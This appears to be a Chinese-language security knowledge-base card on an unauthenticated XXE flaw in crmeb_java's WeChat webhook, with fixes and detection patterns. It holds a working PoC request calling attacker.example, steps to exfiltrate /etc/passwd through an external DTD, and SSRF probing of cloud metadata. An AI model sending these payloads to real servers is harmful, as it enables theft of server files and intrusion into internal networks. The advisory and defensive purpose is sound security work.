---
id: web-generic-xxe-crmeb-java-wechat-webhook-saxreader
title: crmeb_java 未认证微信回调 /api/public/wechat/message/webHook：XmlUtil 用 SAXReader 默认配置解析请求体触发 XXE
type: scenario
domain: web
path: web/generic/xxe
technique: crmeb-wechat-webhook-saxreader-xxe
tags:
- xxe
- java
- crmeb
- wechat
- webhook
- saxreader
- dom4j
- oob
- unauth
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1069
  verified_at: '2026-12-11T15:10:08+08:00'
  notes: 已对照原文与截图35/36/37/38/48核对：WeChatMessageController /api/public/wechat/message/webHook→init→XmlUtil.xmlToMap、new SAXReader().read(request.getInputStream())、Spring Security /api/public/** anonymous放行均与卡片一致；原文仅有请求样例与源码、未展示回连平台截图，故保持confidence medium并在边界补充证据说明；修正InputStream拼写；无来源/URL泄漏
url: /docs/web/generic/xxe/web-generic-xxe-crmeb-java-wechat-webhook-saxreader/
draft: false
kb_aliases:
- crmeb_java XXE
- 微信回调 XXE
- WeChatMessageController XXE
- XmlUtil SAXReader
- dom4j 外部实体
- webHook XML 解析
---

## 一句话结论

crmeb_java v1.3.4 的微信开放平台回调 `POST /api/public/wechat/message/webHook` 属于 Spring Security 放行的 `/api/public/**` 匿名路径，控制器把 `HttpServletRequest` 直接交给 `XmlUtil.xmlToMap`，后者用 `new SAXReader().read(request.getInputStream())` 以 dom4j 默认配置解析请求体，未禁用 DOCTYPE 与外部实体；解析器未加固时，攻击者无需登录即可提交带外部实体的 XML 触发 XXE 外带（DNS/HTTP 回连），并可按盲 XXE 方式扩展文件读取。

## 原理

- 调用链：`WeChatMessageController`（`@RequestMapping("/api/public/wechat/message")`）的 `@PostMapping("/webHook")` → `weChatMessageService.init(request)` → `XmlUtil.xmlToMap(request)`；该方法中 `InputStream in = request.getInputStream(); Document doc = reader.read(in);`，reader 是直接 `new SAXReader()` 创建的。
- dom4j `SAXReader` 默认沿用底层 SAX 解析器的默认行为，允许 DOCTYPE 声明与外部通用实体；解析时遇到 `<!ENTITY xxe SYSTEM "http://attacker/">` 并在元素文本中 `&xxe;` 引用，就会主动向该 URL 发起请求，造成盲 XXE。
- 入口无需认证：项目 Spring Security 配置把 `/api/public/**` 设为 `anonymous()`，微信回调必须公开，安全边界只能靠解析器加固。
- 响应只把根节点子元素映射为 map，通常不回显实体内容，因此以 OOB（DNS/HTTP）确认解析发生，再通过参数实体 + 外部 DTD 把文件内容拼进 URL 实现盲外带。
- 为什么成立：dom4j 默认不启用 `disallow-doctype-decl`/`external-general-entities=false`，只要解析的 XML 来自攻击者且解析器未加固即触发。

## 触发条件

- 目标为 crmeb_java v1.3.4（原文审计版本）且存在 `/api/public/wechat/message/webHook` 回调接口。
- 解析路径使用未加固的 `new SAXReader().read(...)`（或等价的 dom4j 默认配置）。
- 目标进程可出网做 DNS/HTTP 回连；文件读取还要求进程对目标文件可读且外带通道可用。
- 若解析器已禁 DOCTYPE/外部实体，或接口在解析前做严格结构校验，则不成立。

## 利用步骤

1. 确认回调接口可达：`POST /api/public/wechat/message/webHook`，Content-Type 用 `application/xml` 或 `text/xml`。
2. 提交最小外部实体 XML，实体指向自建 DNS/HTTP 平台：
   ```xml
   <?xml version="1.0"?>
   <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.example/xxe">]>
   <foo><x>&xxe;</x></foo>
   ```
3. 在平台观察 DNS 查询与 HTTP GET /xxe；即使接口返回业务错误或空结果，只要回连出现即证明实体被解析。
4. 盲外带文件：外部 DTD 中声明 `<!ENTITY % file SYSTEM "file:///etc/passwd">` 与 `<!ENTITY % dtd SYSTEM "http://attacker.example/evil.dtd">%dtd;`，在 evil.dtd 中把 `%file;` 拼进回连 URL。
5. 也可把 `SYSTEM` 换成内网地址做端口/服务探测（SSRF 面）。

## PoC

```http
POST /api/public/wechat/message/webHook HTTP/1.1
Host: target:8080
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.example/xxe">]>
<foo><x>&xxe;</x></foo>
```

```text
预期：攻击者 DNS/HTTP 平台收到来自目标服务器的解析请求；
接口自身可能返回 200/业务异常，均不影响 XXE 已触发。
```

## 变体与关联

- 变体：外部 DTD 参数实体外带 `file://` 内容；`http://169.254.169.254/...` 探测云元数据；`jar:`、`netdoc:` 取决于解析器。
- 关联：[[web-generic-xxe-whir-ezoffice-weixin-callback-xmlparse]]（同为微信回调、验签前解析的 XXE）、[[web-generic-xxe-artery-erp-richclient-openform]]（SAXReader 默认配置 XXE）、[[web-generic-xxe-dom4j-parsemodxmlstr-inband-read]]（dom4j 解析请求 XML 有回显 XXE）。
- 边界：需要解析器未加固；若使用 `SAXReader.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)` 等配置即失效。另：原文仅给出源码与请求样例、未展示回连平台截图，本卡为代码级判定，实际是否触发应以 DNS/HTTP 回连实测确认（故 confidence 标 medium）。

## 检测与防御

- 修复：解析前对 `SAXReader` 设置 `disallow-doctype-decl=true`、`external-general-entities=false`、`external-parameter-entities=false`，或改用 `DocumentBuilderFactory` 并显式关闭外部实体；本质是禁止 DOCTYPE。
- 加固：公开回调接口只接受符合微信协议的最小 XML；限制请求体大小与 Content-Type；回调路径前面加签名/解密校验不能替代解析器加固（解析发生在校验前）。
- 检测：请求体出现 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM`、`file://`；应用进程发起异常 DNS/HTTP 连接；接口日志中出现外部实体引用。
